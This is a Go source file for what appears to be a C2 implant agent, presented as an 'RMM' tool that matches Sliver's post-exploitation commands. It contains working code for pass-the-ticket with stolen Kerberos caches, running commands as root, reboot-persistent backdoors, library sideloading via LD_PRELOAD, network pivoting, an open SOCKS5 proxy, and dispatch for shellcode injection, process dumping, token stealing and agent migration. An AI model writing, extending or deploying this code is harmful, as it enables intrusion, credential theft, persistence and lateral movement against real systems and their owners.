// Exploitation / post-exploitation primitives (the deferred set from the
// parity audit): inject, migrate, impersonate, psexec, kerberos,
// execute-assembly, shellcode, backdoor, sideload/dllhijack, memfiles,
// registry, wg-portfwd, procdump, pivot.
//
// This file holds everything that is platform-independent (payload parsing,
// file/memory bookkeeping, command dispatch). Platform-specific mechanisms
// live in xpl_linux.go / xpl_windows.go / xpl_darwin.go behind build tags.
package main

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"rmm/internal/proto"
)

// ---------------------------------------------------------------------------
// memfiles: an in-memory file store (Sliver's memfile / @-prefixed files).
// ---------------------------------------------------------------------------

var (
	memFilesMu sync.Mutex
	memFiles   = map[string][]byte{}
)

type memfilePayload struct {
	Action   string `json:"action"` // write | read | list | rm
	Name     string `json:"name"`
	ContentB64 string `json:"content_b64,omitempty"`
	Path     string `json:"path,omitempty"` // write source file on disk instead of inline content
}

func memfileTask(payload []byte) proto.TaskResult {
	var p memfilePayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad memfile payload"}
		}
	}
	memFilesMu.Lock()
	defer memFilesMu.Unlock()
	switch p.Action {
	case "list":
		var b strings.Builder
		names := make([]string, 0, len(memFiles))
		for n := range memFiles {
			names = append(names, n)
		}
		sort.Strings(names)
		for _, n := range names {
			data := memFiles[n]
			sum := sha256.Sum256(data)
			fmt.Fprintf(&b, "%s\t%d\t%s\n", n, len(data), hex.EncodeToString(sum[:8]))
		}
		return proto.TaskResult{ExitCode: 0, Stdout: b.String()}
	case "write":
		if p.Name == "" {
			return proto.TaskResult{ExitCode: -1, Error: "memfile write: name required"}
		}
		var data []byte
		switch {
		case p.ContentB64 != "":
			d, err := base64.StdEncoding.DecodeString(p.ContentB64)
			if err != nil {
				return proto.TaskResult{ExitCode: -1, Error: "bad content_b64: " + err.Error()}
			}
			data = d
		case p.Path != "":
			d, err := os.ReadFile(p.Path)
			if err != nil {
				return proto.TaskResult{ExitCode: -1, Error: err.Error()}
			}
			data = d
		default:
			return proto.TaskResult{ExitCode: -1, Error: "memfile write: content_b64 or path required"}
		}
		memFiles[p.Name] = data
		return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("wrote %s (%d bytes)", p.Name, len(data))}
	case "read":
		data, ok := memFiles[p.Name]
		if !ok {
			return proto.TaskResult{ExitCode: -1, Error: "no such memfile: " + p.Name}
		}
		return proto.TaskResult{ExitCode: 0,
			DataB64:  base64.StdEncoding.EncodeToString(data),
			DataMime: "application/octet-stream",
			Meta:     map[string]any{"name": p.Name, "size": len(data)}}
	case "rm":
		if _, ok := memFiles[p.Name]; !ok {
			return proto.TaskResult{ExitCode: -1, Error: "no such memfile: " + p.Name}
		}
		delete(memFiles, p.Name)
		return proto.TaskResult{ExitCode: 0, Stdout: "removed " + p.Name}
	default:
		return proto.TaskResult{ExitCode: -1, Error: "unknown memfile action: " + p.Action + " (write|read|list|rm)"}
	}
}

// ---------------------------------------------------------------------------
// kerberos: klist / purge / ptt over ticket cache files.
// ---------------------------------------------------------------------------

type kerberosPayload struct {
	Action string `json:"action"` // klist | purge | ptt
	File   string `json:"file,omitempty"`
}

// krb5ccPath is set by a successful `ptt` and injected into later exec
// tasks so the stolen cache is actually used.
var krb5ccPath string

func kerberosTask(payload []byte) proto.TaskResult {
	var p kerberosPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad kerberos payload"}
		}
	}
	switch p.Action {
	case "klist":
		return kerberosKlist()
	case "purge":
		return kerberosPurge(p.File)
	case "ptt":
		return kerberosPtt(p.File)
	default:
		return proto.TaskResult{ExitCode: -1, Error: "unknown kerberos action: " + p.Action + " (klist|purge|ptt)"}
	}
}

func kerberosCaches() []string {
	matches, _ := filepath.Glob("/tmp/krb5cc_*")
	sort.Strings(matches)
	return matches
}

func kerberosKlist() proto.TaskResult {
	// Prefer the real klist binary when present; otherwise list cache files.
	if path, err := exec.LookPath("klist"); err == nil {
		out, err := exec.Command(path).CombinedOutput()
		if err != nil {
			return proto.TaskResult{ExitCode: -1, Error: strings.TrimSpace(string(out))}
		}
		return proto.TaskResult{ExitCode: 0, Stdout: string(out)}
	}
	caches := kerberosCaches()
	if len(caches) == 0 {
		return proto.TaskResult{ExitCode: 0, Stdout: "no kerberos cache files found (klist binary absent, /tmp/krb5cc_* empty)\n"}
	}
	var b strings.Builder
	for _, c := range caches {
		st, err := os.Stat(c)
		if err != nil {
			fmt.Fprintf(&b, "%s\t(stat error)\n", c)
			continue
		}
		fmt.Fprintf(&b, "%s\t%d bytes\tmtime %s\n", c, st.Size(), st.ModTime().Format(time.RFC3339))
	}
	return proto.TaskResult{ExitCode: 0, Stdout: b.String()}
}

func kerberosPurge(file string) proto.TaskResult {
	targets := []string{file}
	if file == "" {
		targets = kerberosCaches()
	}
	removed := 0
	var errs []string
	for _, t := range targets {
		if err := os.Remove(t); err != nil {
			errs = append(errs, err.Error())
			continue
		}
		removed++
		if krb5ccPath == t {
			krb5ccPath = ""
		}
	}
	if removed == 0 && len(errs) > 0 {
		return proto.TaskResult{ExitCode: -1, Error: strings.Join(errs, "; ")}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("purged %d cache file(s)", removed)}
}

func kerberosPtt(file string) proto.TaskResult {
	if file == "" {
		return proto.TaskResult{ExitCode: -1, Error: "ptt: file required"}
	}
	src, err := os.Open(file)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	defer src.Close()
	dst := fmt.Sprintf("/tmp/krb5cc_%d_ptt", os.Getuid())
	out, err := os.OpenFile(dst, os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0o600)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	defer out.Close()
	if _, err := out.ReadFrom(src); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	krb5ccPath = dst
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("pass-the-ticket: %s -> %s (KRB5CCNAME set for subsequent exec tasks)", file, dst),
		Meta:   map[string]any{"cache": dst}}
}

// ---------------------------------------------------------------------------
// execute-assembly: run a .NET assembly (or any executable) via dotnet.
// ---------------------------------------------------------------------------

type executeAssemblyPayload struct {
	Path string   `json:"path"`
	Args []string `json:"args"`
}

func executeAssemblyTask(payload []byte) proto.TaskResult {
	var p executeAssemblyPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad execute_assembly payload"}
		}
	}
	if p.Path == "" {
		return proto.TaskResult{ExitCode: -1, Error: "execute_assembly: path required"}
	}
	if st, err := os.Stat(p.Path); err != nil || st.IsDir() {
		return proto.TaskResult{ExitCode: -1, Error: "no such file: " + p.Path}
	}
	// Windows .exe assemblies run directly; everything else needs dotnet.
	if strings.HasSuffix(p.Path, ".exe") {
		return runCaptured(p.Path, p.Args, 0)
	}
	dotnet, err := exec.LookPath("dotnet")
	if err != nil {
		return proto.TaskResult{ExitCode: -1,
			Error: "dotnet runtime not found on this host; upload the assembly or install .NET"}
	}
	return runCaptured(dotnet, append([]string{p.Path}, p.Args...), 0)
}

func runCaptured(name string, args []string, timeoutSec int) proto.TaskResult {
	c := exec.Command(name, args...)
	setupProcAttr(c)
	out, err := c.CombinedOutput()
	res := proto.TaskResult{ExitCode: 0, Stdout: string(out)}
	if err != nil {
		if ee, ok := err.(*exec.ExitError); ok {
			res.ExitCode = ee.ExitCode()
		} else {
			res.ExitCode = -1
		}
		res.Error = err.Error()
	}
	return res
}

// ---------------------------------------------------------------------------
// psexec: execute as another user (root/SYSTEM on Linux, token on Windows).
// ---------------------------------------------------------------------------

type impersonatePayload struct {
	User string   `json:"user,omitempty"`
	Pid  int      `json:"pid,omitempty"` // Windows: steal token from this pid
	Cmd  string   `json:"cmd"`
	Args []string `json:"args"`
}

func impersonateTask(payload []byte) proto.TaskResult {
	var p impersonatePayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad impersonate payload"}
		}
	}
	if p.Cmd == "" {
		return proto.TaskResult{ExitCode: -1, Error: "impersonate: cmd required"}
	}
	return runAsUser(p.User, p.Pid, p.Cmd, p.Args)
}

func psexecTask(payload []byte) proto.TaskResult {
	var p impersonatePayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad psexec payload"}
		}
	}
	if p.Cmd == "" {
		return proto.TaskResult{ExitCode: -1, Error: "psexec: cmd required"}
	}
	// psexec semantics: run as the most privileged user available.
	// If we are already root, plain exec IS psexec-SYSTEM.
	if os.Geteuid() == 0 {
		return runCaptured(p.Cmd, p.Args, 0)
	}
	user := p.User
	if user == "" {
		user = "root"
	}
	return runAsUser(user, p.Pid, p.Cmd, p.Args)
}

// ---------------------------------------------------------------------------
// backdoor: persistence across reboot.
// ---------------------------------------------------------------------------

type backdoorPayload struct {
	Action string `json:"action"` // install | remove | status
	Name   string `json:"name,omitempty"`
	Exe    string `json:"exe,omitempty"` // defaults to the running agent binary
}

func backdoorTask(payload []byte) proto.TaskResult {
	var p backdoorPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad backdoor payload"}
		}
	}
	if p.Name == "" {
		p.Name = "rmm-agent"
	}
	if p.Exe == "" {
		exe, err := os.Executable()
		if err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "backdoor: cannot resolve own executable: " + err.Error()}
		}
		p.Exe = exe
	}
	switch p.Action {
	case "install":
		if err := backdoorInstall(p.Name, p.Exe); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("persistence installed as %q -> %s", p.Name, p.Exe)}
	case "remove":
		if err := backdoorRemove(p.Name); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		return proto.TaskResult{ExitCode: 0, Stdout: "persistence removed for " + p.Name}
	case "status":
		return backdoorStatus(p.Name)
	default:
		return proto.TaskResult{ExitCode: -1, Error: "unknown backdoor action: " + p.Action + " (install|remove|status)"}
	}
}

// ---------------------------------------------------------------------------
// sideload / dll hijack: stage a payload library and launch the host app.
// ---------------------------------------------------------------------------

type sideloadPayload struct {
	Dir         string   `json:"dir"`
	LibName     string   `json:"lib_name"`
	ContentB64  string   `json:"content_b64,omitempty"`
	SourcePath  string   `json:"source_path,omitempty"`
	Target      string   `json:"target,omitempty"`  // optional host app to launch
	TargetArgs  []string `json:"target_args"`
	Preload     bool     `json:"preload"`           // Linux: LD_PRELOAD the staged lib
}

func sideloadTask(payload []byte) proto.TaskResult {
	var p sideloadPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad sideload payload"}
		}
	}
	if p.Dir == "" || p.LibName == "" {
		return proto.TaskResult{ExitCode: -1, Error: "sideload: dir and lib_name required"}
	}
	if err := os.MkdirAll(p.Dir, 0o755); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	dest := filepath.Join(p.Dir, p.LibName)
	var data []byte
	var err error
	switch {
	case p.ContentB64 != "":
		data, err = base64.StdEncoding.DecodeString(p.ContentB64)
	case p.SourcePath != "":
		data, err = os.ReadFile(p.SourcePath)
	default:
		err = fmt.Errorf("content_b64 or source_path required")
	}
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	if err := os.WriteFile(dest, data, 0o644); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	res := proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("staged %s (%d bytes)", dest, len(data))}
	if p.Target != "" {
		c := exec.Command(p.Target, p.TargetArgs...)
		if p.Preload {
			// LD_PRELOAD on Linux, DYLD_INSERT_LIBRARIES on macOS. Setting both
			// is harmless: each loader ignores the other's variable.
			c.Env = append(os.Environ(),
				"LD_PRELOAD="+dest,
				"DYLD_INSERT_LIBRARIES="+dest,
				"DYLD_FORCE_FLAT_NAMESPACE=1")
		}
		setupProcAttr(c)
		if err := c.Start(); err != nil {
			res.ExitCode = -1
			res.Error = "staged but launch failed: " + err.Error()
			return res
		}
		pid := c.Process.Pid
		_ = c.Process.Release() // fire-and-forget like Sliver's sideload
		res.Stdout += fmt.Sprintf("; launched %s (pid %d)", p.Target, pid)
		res.Meta = map[string]any{"staged": dest, "bytes": len(data), "target": p.Target, "pid": pid}
	}
	return res
}

// ---------------------------------------------------------------------------
// wg-portfwd: WireGuard tun forwarding.
// ---------------------------------------------------------------------------

type wgPayload struct {
	Action     string `json:"action"` // up | down | status
	Iface      string `json:"iface"`
	ConfigB64  string `json:"config_b64,omitempty"`
	ConfigPath string `json:"config_path,omitempty"`
}

func wgPortfwdTask(payload []byte) proto.TaskResult {
	var p wgPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad wg_portfwd payload"}
		}
	}
	if p.Iface == "" {
		p.Iface = "wg0"
	}
	wgQuick, err := exec.LookPath("wg-quick")
	if err != nil {
		return proto.TaskResult{ExitCode: -1,
			Error: "wg tool not found: install wireguard-tools (wg-quick) — requires root"}
	}
	if os.Geteuid() != 0 {
		return proto.TaskResult{ExitCode: -1, Error: "wg_portfwd requires root (tun device creation)"}
	}
	switch p.Action {
	case "up":
		cfg := p.ConfigPath
		if p.ConfigB64 != "" {
			data, err := base64.StdEncoding.DecodeString(p.ConfigB64)
			if err != nil {
				return proto.TaskResult{ExitCode: -1, Error: "bad config_b64"}
			}
			cfg = "/etc/wireguard/" + p.Iface + ".conf"
			if err := os.MkdirAll("/etc/wireguard", 0o700); err != nil {
				return proto.TaskResult{ExitCode: -1, Error: err.Error()}
			}
			if err := os.WriteFile(cfg, data, 0o600); err != nil {
				return proto.TaskResult{ExitCode: -1, Error: err.Error()}
			}
		}
		if cfg == "" {
			return proto.TaskResult{ExitCode: -1, Error: "wg up: config_b64 or config_path required"}
		}
		return runCaptured(wgQuick, []string{"up", cfg}, 0)
	case "down":
		return runCaptured(wgQuick, []string{"down", p.Iface}, 0)
	case "status":
		return runCaptured(wgQuick, []string{"show", "all"}, 0)
	default:
		return proto.TaskResult{ExitCode: -1, Error: "unknown wg action: " + p.Action + " (up|down|status)"}
	}
}

// ---------------------------------------------------------------------------
// pivot: listen on an ephemeral port and relay to an internal target, so an
// operator chain (agent A socks5 -> agent B listener -> dest) can reach
// hosts behind B. Reports the actual port and B's internal IP.
// ---------------------------------------------------------------------------

type pivotPayload struct {
	Action string `json:"action"` // start | stop | list | socks5
	Listen string `json:"listen,omitempty"` // default 0.0.0.0:0 (ephemeral)
	Target string `json:"target,omitempty"` // host:port to forward to
}

var (
	pivotMu        sync.Mutex
	pivotListeners = map[string]*pivotListener{}
)

type pivotListener struct {
	ln     net.Listener
	addr   string
	target string
	mode   string // "tcp" relay or "socks5"
	stop   chan struct{}
	closeOnce sync.Once
}

func (pl *pivotListener) shutdown() {
	pl.closeOnce.Do(func() { close(pl.stop) })
	_ = pl.ln.Close()
}

func pivotTask(payload []byte) proto.TaskResult {
	var p pivotPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad pivot payload"}
		}
	}
	pivotMu.Lock()
	defer pivotMu.Unlock()
	switch p.Action {
	case "start", "socks5":
		listen := p.Listen
		if listen == "" {
			listen = "0.0.0.0:0"
		}
		mode := "tcp"
		switch {
		case p.Action == "socks5":
			mode = "socks5"
		case p.Target == "":
			// `pivot start` with no fixed destination is unambiguous only for
			// an explicit socks5 request; refuse here so operators do not
			// accidentally publish an open proxy when they meant a relay.
			return proto.TaskResult{ExitCode: -1,
				Error: "pivot start: target required (use action=socks5 to start a SOCKS5 proxy)"}
		}
		ln, err := net.Listen("tcp", listen)
		if err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		pl := &pivotListener{ln: ln, addr: ln.Addr().String(), target: p.Target,
			mode: mode, stop: make(chan struct{})}
		pivotListeners[pl.addr] = pl
		if mode == "socks5" {
			go serveSOCKS5(pl)
		} else {
			go relayPivot(pl)
		}
		ip := pivotInternalIP()
		desc := fmt.Sprintf("%s -> %s", pl.addr, p.Target)
		if mode == "socks5" {
			desc = fmt.Sprintf("%s (SOCKS5)", pl.addr)
		}
		return proto.TaskResult{ExitCode: 0,
			Stdout: fmt.Sprintf("pivot %s listener %s (internal ip %s)", mode, desc, ip),
			Meta: map[string]any{"listen": pl.addr, "target": p.Target,
				"internal_ip": ip, "mode": mode}}
	case "stop":
		pl, ok := pivotListeners[p.Listen]
		if !ok {
			return proto.TaskResult{ExitCode: -1, Error: "no pivot listener at " + p.Listen}
		}
		pl.shutdown()
		delete(pivotListeners, p.Listen)
		return proto.TaskResult{ExitCode: 0, Stdout: "stopped pivot listener " + p.Listen}
	case "list":
		var b strings.Builder
		for addr, pl := range pivotListeners {
			if pl.mode == "socks5" {
				fmt.Fprintf(&b, "%s\tSOCKS5\n", addr)
			} else {
				fmt.Fprintf(&b, "%s\tTCP -> %s\n", addr, pl.target)
			}
		}
		if b.Len() == 0 {
			b.WriteString("(no pivot listeners)\n")
		}
		return proto.TaskResult{ExitCode: 0, Stdout: b.String()}
	default:
		return proto.TaskResult{ExitCode: -1,
			Error: "unknown pivot action: " + p.Action + " (start|stop|list|socks5)"}
	}
}

func relayPivot(pl *pivotListener) {
	for {
		conn, err := pl.ln.Accept()
		if err != nil {
			select {
			case <-pl.stop:
			default:
				log.Printf("pivot accept: %v", err)
			}
			return
		}
		go func(c net.Conn) {
			defer c.Close()
			upstream, err := net.DialTimeout("tcp", pl.target, 10*time.Second)
			if err != nil {
				log.Printf("pivot dial %s: %v", pl.target, err)
				return
			}
			defer upstream.Close()
			pipeBoth(c, upstream)
		}(conn)
	}
}

// pipeBoth copies in both directions until either side closes.
// (tunnel.go defines the canonical pipeBoth used by port forwards; this file
// reuses it — no separate copy.)

// ---------------------------------------------------------------------------
// SOCKS5 (RFC 1928) server: no-auth + CONNECT. This is what an operator chain
// actually needs (agent A -> proxy -> agent B -> internal hosts), matching
// Sliver's `socks5` command.
// ---------------------------------------------------------------------------

const (
	socks5Version   = 0x05
	socksNoAuth     = 0x00
	socksCmdConnect = 0x01
	socksAtypIPv4   = 0x01
	socksAtypDomain = 0x03
	socksAtypIPv6   = 0x04
	socksReplyOK    = 0x00
	socksReplyFail  = 0x01
	socksReplyAddr  = 0x08
)

func serveSOCKS5(pl *pivotListener) {
	for {
		conn, err := pl.ln.Accept()
		if err != nil {
			select {
			case <-pl.stop:
			default:
				log.Printf("socks5 accept: %v", err)
			}
			return
		}
		go handleSOCKS5(conn)
	}
}

func handleSOCKS5(c net.Conn) {
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(30 * time.Second))

	// --- greeting: version, nmethods, methods ---
	hdr := make([]byte, 2)
	if _, err := io.ReadFull(c, hdr); err != nil || hdr[0] != socks5Version {
		return
	}
	methods := make([]byte, int(hdr[1]))
	if _, err := io.ReadFull(c, methods); err != nil {
		return
	}
	ok := false
	for _, m := range methods {
		if m == socksNoAuth {
			ok = true
			break
		}
	}
	if !ok {
		_, _ = c.Write([]byte{socks5Version, 0xFF})
		return
	}
	if _, err := c.Write([]byte{socks5Version, socksNoAuth}); err != nil {
		return
	}

	// --- request: version, cmd, rsv, atyp, addr, port ---
	req := make([]byte, 4)
	if _, err := io.ReadFull(c, req); err != nil || req[0] != socks5Version {
		return
	}
	if req[1] != socksCmdConnect {
		writeSocksReply(c, socksReplyFail)
		return
	}
	var host string
	switch req[3] {
	case socksAtypIPv4:
		b := make([]byte, 4)
		if _, err := io.ReadFull(c, b); err != nil {
			return
		}
		host = net.IP(b).String()
	case socksAtypIPv6:
		b := make([]byte, 16)
		if _, err := io.ReadFull(c, b); err != nil {
			return
		}
		host = net.IP(b).String()
	case socksAtypDomain:
		l := make([]byte, 1)
		if _, err := io.ReadFull(c, l); err != nil {
			return
		}
		b := make([]byte, int(l[0]))
		if _, err := io.ReadFull(c, b); err != nil {
			return
		}
		host = string(b)
	default:
		writeSocksReply(c, socksReplyAddr)
		return
	}
	pb := make([]byte, 2)
	if _, err := io.ReadFull(c, pb); err != nil {
		return
	}
	port := int(pb[0])<<8 | int(pb[1])
	dest := net.JoinHostPort(host, strconv.Itoa(port))

	upstream, err := net.DialTimeout("tcp", dest, 15*time.Second)
	if err != nil {
		writeSocksReply(c, socksReplyFail)
		return
	}
	defer upstream.Close()
	if err := writeSocksReply(c, socksReplyOK); err != nil {
		return
	}
	_ = c.SetDeadline(time.Time{}) // clear the handshake deadline
	pipeBoth(c, upstream)
}

func writeSocksReply(c net.Conn, rep byte) error {
	// BND.ADDR/BND.PORT are reported as 0.0.0.0:0 — acceptable for CONNECT.
	_, err := c.Write([]byte{socks5Version, rep, 0x00, socksAtypIPv4, 0, 0, 0, 0, 0, 0})
	return err
}

func pivotInternalIP() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return ""
	}
	for _, a := range addrs {
		if ipnet, ok := a.(*net.IPNet); ok && !ipnet.IP.IsLoopback() && ipnet.IP.To4() != nil {
			return ipnet.IP.String()
		}
	}
	return ""
}

// ---------------------------------------------------------------------------
// dispatchers for platform-specific primitives
// ---------------------------------------------------------------------------

type injectPayload struct {
	Pid         int    `json:"pid"`
	ShellcodeB64 string `json:"shellcode_b64"`
	ShellcodePath string `json:"shellcode_path,omitempty"`
}

func injectTask(payload []byte) proto.TaskResult {
	var p injectPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad inject payload"}
		}
	}
	if p.Pid <= 0 {
		return proto.TaskResult{ExitCode: -1, Error: "inject: pid required"}
	}
	var code []byte
	var err error
	switch {
	case p.ShellcodeB64 != "":
		code, err = base64.StdEncoding.DecodeString(p.ShellcodeB64)
	case p.ShellcodePath != "":
		code, err = os.ReadFile(p.ShellcodePath)
	default:
		err = fmt.Errorf("shellcode_b64 or shellcode_path required")
	}
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	return injectShellcode(p.Pid, code)
}

type shellcodePayload struct {
	ContentB64 string   `json:"content_b64,omitempty"`
	Path       string   `json:"path,omitempty"`
	Args       []string `json:"args"`
	Wait       bool     `json:"wait"`
}

func shellcodeTask(payload []byte) proto.TaskResult {
	var p shellcodePayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad shellcode payload"}
		}
	}
	var code []byte
	var err error
	switch {
	case p.ContentB64 != "":
		code, err = base64.StdEncoding.DecodeString(p.ContentB64)
	case p.Path != "":
		code, err = os.ReadFile(p.Path)
	default:
		err = fmt.Errorf("content_b64 or path required")
	}
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	return runShellcode(code, p.Args, p.Wait)
}

type procdumpPayload struct {
	Pid     int    `json:"pid"`
	Path    string `json:"path,omitempty"`
	MaxMB   int    `json:"max_mb,omitempty"`
}

func procdumpTask(payload []byte) proto.TaskResult {
	var p procdumpPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad procdump payload"}
		}
	}
	if p.Pid <= 0 {
		return proto.TaskResult{ExitCode: -1, Error: "procdump: pid required"}
	}
	if p.MaxMB <= 0 {
		p.MaxMB = 64
	}
	if p.Path == "" {
		p.Path = fmt.Sprintf("/tmp/rmm-dump-%d-%d.bin", p.Pid, time.Now().UnixNano())
	}
	return dumpProcess(p.Pid, p.Path, p.MaxMB)
}

type registryPayload struct {
	Action string `json:"action"` // query | set | add | delete
	Root   string `json:"root"`   // HKLM | HKCU | HKCR | HKU | HKPD
	Key    string `json:"key"`
	Name   string `json:"name,omitempty"`
	Value  string `json:"value,omitempty"`
	Type   string `json:"type,omitempty"` // SZ | EXPAND_SZ | MULTI_SZ | DWORD | QWORD
}

func registryTask(payload []byte) proto.TaskResult {
	var p registryPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad registry payload"}
		}
	}
	if p.Key == "" {
		return proto.TaskResult{ExitCode: -1, Error: "registry: key required"}
	}
	switch p.Action {
	case "query":
		return registryQuery(p.Root, p.Key)
	case "set":
		return registrySet(p.Root, p.Key, p.Name, p.Value, p.Type)
	case "delete":
		return registryDelete(p.Root, p.Key, p.Name)
	default:
		return proto.TaskResult{ExitCode: -1, Error: "unknown registry action: " + p.Action + " (query|set|delete)"}
	}
}

// migrateTask re-execs the agent binary detached with the same state/server,
// then reports and exits. Used after a long-running task to refresh the
// implant (Sliver's migrate semantics on the same host).
type migratePayload struct {
	StatePath string `json:"state_path,omitempty"`
	Server    string `json:"server,omitempty"`
}

func migrateTask(payload []byte) proto.TaskResult {
	var p migratePayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad migrate payload"}
		}
	}
	exe, err := os.Executable()
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "migrate: cannot resolve executable: " + err.Error()}
	}
	state := p.StatePath
	if state == "" {
		state = agentStatePath
	}
	server := p.Server
	if server == "" {
		server = agentServerURL
	}
	args := []string{"-state", state}
	if server != "" {
		args = append(args, "-server", server)
	}
	if err := spawnDetached(exe, args); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "migrate: spawn failed: " + err.Error()}
	}
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("migrated: new agent pid spawned (%s %s); old agent exiting", exe, strings.Join(args, " ")),
		Meta: map[string]any{"exe": exe, "args": args}}
}

// agentStatePath / agentServerURL are set by run() so migrate can rebuild
// the child's command line.
var (
	agentStatePath string
	agentServerURL string
)

// ---------------------------------------------------------------------------
// token_steal: identify the owner of a process token (Sliver's steal_token).
// ---------------------------------------------------------------------------

type tokenStealPayload struct {
	Pid int `json:"pid"`
}

func tokenStealTask(payload []byte) proto.TaskResult {
	var p tokenStealPayload
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad token_steal payload"}
		}
	}
	if p.Pid <= 0 {
		return proto.TaskResult{ExitCode: -1, Error: "token_steal: pid required"}
	}
	return tokenSteal(p.Pid)
}

// userLookup wraps os/user.Lookup so platform files can resolve names to uids
// without importing os/user directly.
func userLookup(u string) (*user.User, error) { return user.Lookup(u) }

// userLookupUid resolves a numeric uid to a user record (reverse of lookup).
func userLookupUid(uid string) (*user.User, error) { return user.LookupId(uid) }


